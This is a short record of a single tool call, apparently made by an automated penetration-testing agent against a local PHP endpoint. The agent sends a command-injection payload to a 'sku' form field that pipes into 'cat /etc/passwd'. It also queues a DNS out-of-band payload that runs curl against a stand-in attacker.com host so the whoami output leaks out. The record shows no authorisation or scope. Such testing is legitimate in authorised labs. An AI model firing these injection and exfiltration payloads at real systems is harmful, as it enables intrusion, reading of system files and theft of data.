# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 or 302 returned; check response body for /etc/passwd content or command execution results","directly_call_identifier":"test_sku_add_cmdi_or_pipe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test||cat /etc/passwd\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"next_movements":[{"id":"test_sku_add_cmdi_or_pipe","op":"doing"},{"id":"test_sku_add_cmdi_sleep","op":"doing"},{"content":"测试DNS外带Payload：sku=test;curl $(whoami).attacker.com","id":"test_sku_add_cmdi_dns_oob","op":"add"}]}
```

